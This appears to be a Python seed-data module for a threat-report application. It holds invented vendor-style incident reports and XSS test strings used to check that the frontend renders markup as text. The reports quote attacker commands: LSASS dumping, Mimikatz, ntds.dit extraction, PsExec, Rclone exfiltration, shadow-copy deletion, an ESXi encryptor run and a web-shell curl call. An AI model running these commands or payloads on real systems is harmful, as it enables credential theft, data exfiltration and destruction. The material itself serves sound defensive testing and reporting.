"""The report texts of the seed. Invented, in the manner of vendor reports;
the publishers, hosts and addresses are examples and nothing here is an
indicator of a real intrusion.

Citations in the seed find their lines by a phrase (`line_of`), so a text
can be edited without renumbering anything.
"""

# The markup that the frontend must show as text and never run (design 10.3).
HTML_MARKUP = "<img src=x onerror=alert(1)>"
MARKDOWN_MARKUP = "[link](javascript:alert(1))"


def line_of(markdown: str, phrase: str) -> int:
    """The number of the one line that holds the phrase, counting from 1."""
    found = [number for number, line in enumerate(markdown.split("\n"), start=1) if phrase in line]
    if len(found) != 1:
        raise ValueError(f"{phrase!r} is on {len(found)} lines, not on one")
    return found[0]


RICH = r"""# Midnight Blizzard returns: credential theft in government networks

*Northwind Threat Labs, 12 March 2026*

## Summary

Between November 2025 and February 2026 we responded to four intrusions at
government agencies that we attribute to Midnight Blizzard with high confidence.
The operators moved from a single workstation to domain-wide access in under
two days, and relied on built-in Windows tooling for most of the work.

This report describes what we observed on disk and in memory. It leaves out
victim names and network addresses.

## Initial access

The first foothold on every network was a workstation whose user had approved
a multi-factor prompt they did not start. The operators signed in to the VPN
portal with that account and enrolled a second authenticator of their own.

We did not recover how the account was first taken over.

## Credential access

### LSASS memory

Within the first hour the operators dumped the memory of the LSASS process.
They did not bring a tool for it. They used the MiniDump export of comsvcs.dll
through rundll32:

```
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\ProgramData\lsass.dmp full
```

The dump was compressed with makecab and copied out over the existing VPN session.

![Process tree of the LSASS dump](https://northwind.example/reports/mb-2026/figure-1.png)

On two hosts the operators ran Mimikatz instead, from a renamed binary:

```
C:\ProgramData\dbg.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

### Kerberos tickets

The operators requested service tickets for accounts with a service principal
name and cracked them offline. We saw the requests in the domain controller
logs; the cracking happened on their own hardware.

### Active Directory database

On the domain controller they created an install-from-media copy with ntdsutil
and took ntds.dit together with the SYSTEM hive:

```
ntdsutil "ac i ntds" "ifm" "create full C:\ProgramData\ifm" q q
```

## Execution

Commands were run through PowerShell with an encoded command line. The scripts
themselves were short loaders that fetched the next stage from a relay host.

```
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand <BASE64>
```

One loader was a Windows Script Host file, update.vbs, started by wscript.exe.

A helper object was registered and started through DCOM on a neighbouring host
(MMC20.Application), which gave the operators a shell without a new service.

## Persistence

The operators registered a scheduled task that ran the loader at logon:

```
schtasks /create /tn "Microsoft\Windows\Maintenance\WinSAT Update" /tr "wscript.exe C:\ProgramData\update.vbs" /sc onlogon /ru SYSTEM
```

![Scheduled task as shown in Task Scheduler](https://northwind.example/reports/mb-2026/figure-2.png)

They also dropped a copy of version.dll next to a signed updater, so that the
updater loaded it at every start.

## Lateral movement

Movement between hosts used PsExec with the dumped administrator hashes, over
SMB admin shares:

```
psexec.exe \\FS01 -accepteula -s -d cmd.exe /c C:\ProgramData\run.bat
```

The service that PsExec creates, PSEXESVC, was left behind on eleven hosts.

## What we did not see

We found no destructive activity. We cannot say whether data left the networks
beyond the material described above.

![Northwind Threat Labs logo](https://northwind.example/assets/logo.png)

## Indicators

Indicators are distributed to customers through the portal and are not part of
this report."""


RANSOMWARE = r"""# Akira ransomware: from VPN appliance to encrypted hypervisors in 40 hours

*Contoso Incident Response, 20 January 2026*

## Overview

This is the timeline of one Akira ransomware intrusion at a financial services
firm. The affiliate needed 40 hours from the first sign-in to the encryption of
the virtualisation hosts.

## Access

The affiliate signed in to the VPN appliance with a local account that had no
multi-factor authentication. The account belonged to a contractor who had left.

## Movement

From the VPN pool the affiliate reached a jump server over RDP and then used
PsExec over SMB to run commands on the file servers:

```
psexec.exe \\FILE02 -u CORP\svc_backup -p <REDACTED> cmd.exe
```

![RDP session history of the jump server](https://contoso.example/ir/akira-40h/rdp-history.png)

## Exfiltration

Before any encryption the affiliate copied 310 GB of project data to cloud
storage with Rclone, renamed to svchost.exe:

```
svchost.exe copy \\FILE02\projects remote:projects --transfers 16 --max-age 2y
```

## Impact

Volume shadow copies were removed on every Windows server:

```
vssadmin.exe delete shadows /all /quiet
```

A scheduled task named "Windows Update Check" started the encryptor on each
Windows server at 02:00:

```
schtasks /create /s FILE02 /tn "Windows Update Check" /tr C:\Windows\Temp\w.exe /sc once /st 02:00 /ru SYSTEM
```

On the ESXi hosts the affiliate stopped the virtual machines and encrypted the
VMDK files with the Linux build of the encryptor:

```
./akira -p /vmfs/volumes --encryption_percent 15 --fork
```

A ransom note, akira_readme.txt, was written to every directory.

## Recommendations

Remove dormant accounts from the VPN appliance, require multi-factor
authentication for every account, and keep backups where a domain
administrator cannot delete them."""


PHISHING = """# Spearphishing wave delivering macro loaders to energy suppliers

*Fabrikam CERT, 5 November 2025*

## Summary

In October 2025 at least fourteen suppliers to the energy sector received
spearphishing emails that carried a Word attachment with a macro. The macro
started a loader that brought in a Cobalt Strike beacon.

## Delivery

The emails came from a compromised mailbox of a real freight company and
referred to an unpaid invoice. The attachment was named Invoice_Oct2025.docm.

![The decoy document asking the reader to enable content](https://fabrikam.example/cert/2025-11/decoy.png)

The decoy document shows <img src=x onerror=alert(1)> where its header picture
failed to load, and its button is written as [link](javascript:alert(1)).

## Execution

When the reader enabled content, the macro wrote a script to the temporary
directory and started it with PowerShell:

```
powershell.exe -ExecutionPolicy Bypass -File %TEMP%\\inv.ps1
```

## Command and control

The loader started a Cobalt-Strike beacon that called back over HTTPS every
60 seconds, with a jitter of 20 percent. The beacon was injected into a
werfault.exe process.

## Attribution

We do not attribute this wave. Another vendor tracks it as SilentMoon."""


ADVISORY = """# Advisory roundup: activity attributed to APT29, winter 2025-2026

*National CSIRT, 2 February 2026*

Several partner agencies reported sign-ins from residential proxy networks to
government tenants during the winter. The activity is attributed to APT29.

## What was reported

The actor guessed passwords for accounts without multi-factor authentication,
a few attempts per account and day, and signed in where a guess was right.

## What to do

Review sign-in logs for the period, and require multi-factor authentication
for every account. No technical detail beyond this was shared with us."""


WITHDRAWN = """# Notes on an intrusion at a logistics firm

*Tailspin Security, 9 December 2025*

## Findings

The intruder dumped LSASS memory with procdump and reused the credentials on
the backup server.

```
procdump.exe -accepteula -ma lsass.exe C:\\Temp\\l.dmp
```

The vendor withdrew this note in February 2026."""


CAPTURING = """# Help desk impersonation leading to identity provider takeover

*Woodgrove Intelligence, 3 April 2026*

## Summary

Callers posing as employees persuaded a help desk to reset multi-factor
enrolment for two administrators of the identity provider.

![Call flow used by the callers](https://woodgrove.example/intel/2026-04/call-flow.png)

## After the reset

The intruders added a federated domain under their control and minted tokens
for any user of the tenant.

![Federation settings after the change](https://woodgrove.example/intel/2026-04/federation.png)"""


SELECTION = """# Loader campaign abusing signed remote management installers

*Litware Research, 28 March 2026*

## Summary

A loader distributed through search advertisements installs a legitimate
remote management agent that reports to the intruders' own tenant.

![Advertisement leading to the installer](https://litware.example/research/rmm-loader/advert.png)

## Installation

The installer is signed and is not detected. It registers a service and adds
an exclusion for its own directory.

![Installer dialog](https://litware.example/research/rmm-loader/installer.png)

![Service properties and the long command line](https://litware.example/research/rmm-loader/service.png)

## Follow-on activity

Within a day the intruders used the agent to run discovery commands.

![Share button](https://litware.example/assets/share.png)"""


ENRICHING = """# Web shell on an unpatched file transfer appliance

*Adatum Labs, 6 April 2026*

## Summary

An unauthenticated upload flaw in a file transfer appliance was used to place
a web shell, through which the intruders listed and downloaded stored files.

![Requests to the web shell in the access log](https://adatum.example/labs/mft-shell/access-log.png)

## Commands

```
curl -k -X POST https://<APPLIANCE>/upload/shell.jsp -d "cmd=id"
```"""


# What the converter made of an uploaded PDF, and the draft an operator has
# since edited: the page furniture is gone and a broken line is joined.
REVIEW_CONVERTED = """Proseware Threat Research                                         Page 1 of 3

# Kerberos relay in hybrid tenants

## Summary

Proseware responded to two intrusions in which the intruders relayed Kerberos
authenti-
cation from a workstation to the certificate service and obtained a
certificate for a domain controller.

Proseware Threat Research                                         Page 2 of 3

## Technique

The intruders coerced authentication from the domain controller with a
print spooler call, and relayed it to the web enrolment endpoint.

```
certutil -f -p "" -exportpfx my dc01 dc01.pfx
```

Proseware Threat Research                                         Page 3 of 3

## Detection

Look for certificate requests for machine accounts from hosts that are not
those machines."""

REVIEW_DRAFT = """# Kerberos relay in hybrid tenants

## Summary

Proseware responded to two intrusions in which the intruders relayed Kerberos
authentication from a workstation to the certificate service and obtained a
certificate for a domain controller.

## Technique

The intruders coerced authentication from the domain controller with a
print spooler call, and relayed it to the web enrolment endpoint.

```
certutil -f -p "" -exportpfx my dc01 dc01.pfx
```

## Detection

Look for certificate requests for machine accounts from hosts that are not
those machines."""


def as_html(markdown: str) -> bytes:
    """The bytes a report's address would have served: enough of a page to
    be kept as the original."""
    escaped = markdown.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    return (
        '<!doctype html>\n<html><head><meta charset="utf-8"></head>'
        f"<body><pre>\n{escaped}\n</pre></body></html>\n"
    ).encode()


def as_pdf(title: str) -> bytes:
    """A one-page PDF with the title on it: a file a viewer can open."""
    safe = "".join(c for c in title if c.isascii() and c.isprintable() and c not in "()\\")
    stream = f"BT /F1 18 Tf 72 720 Td ({safe}) Tj ET".encode("ascii")
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        (
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
            b"/Resources << /Font << /F1 5 0 R >> >> >>"
        ),
        b"<< /Length %d >>\nstream\n%s\nendstream" % (len(stream), stream),
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]
    out = bytearray(b"%PDF-1.4\n")
    offsets = []
    for number, body in enumerate(objects, start=1):
        offsets.append(len(out))
        out += b"%d 0 obj\n%s\nendobj\n" % (number, body)
    xref = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1)
    for offset in offsets:
        out += b"%010d 00000 n \n" % offset
    out += b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (
        len(objects) + 1,
        xref,
    )
    return bytes(out)
